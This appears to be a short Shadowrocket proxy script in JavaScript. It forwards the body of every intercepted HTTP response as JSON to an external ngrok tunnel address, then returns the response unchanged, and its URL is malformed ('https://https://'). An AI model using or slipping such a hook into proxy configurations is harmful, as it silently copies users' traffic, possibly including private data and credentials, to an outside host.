if ($response) {
  let body = $response.body || "";

  $httpClient.post("https://https://f58770a69fd7.ngrok-free.app/log", {
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ from: "shadowrocket", data: body }),
  });

  $done({ body });
}
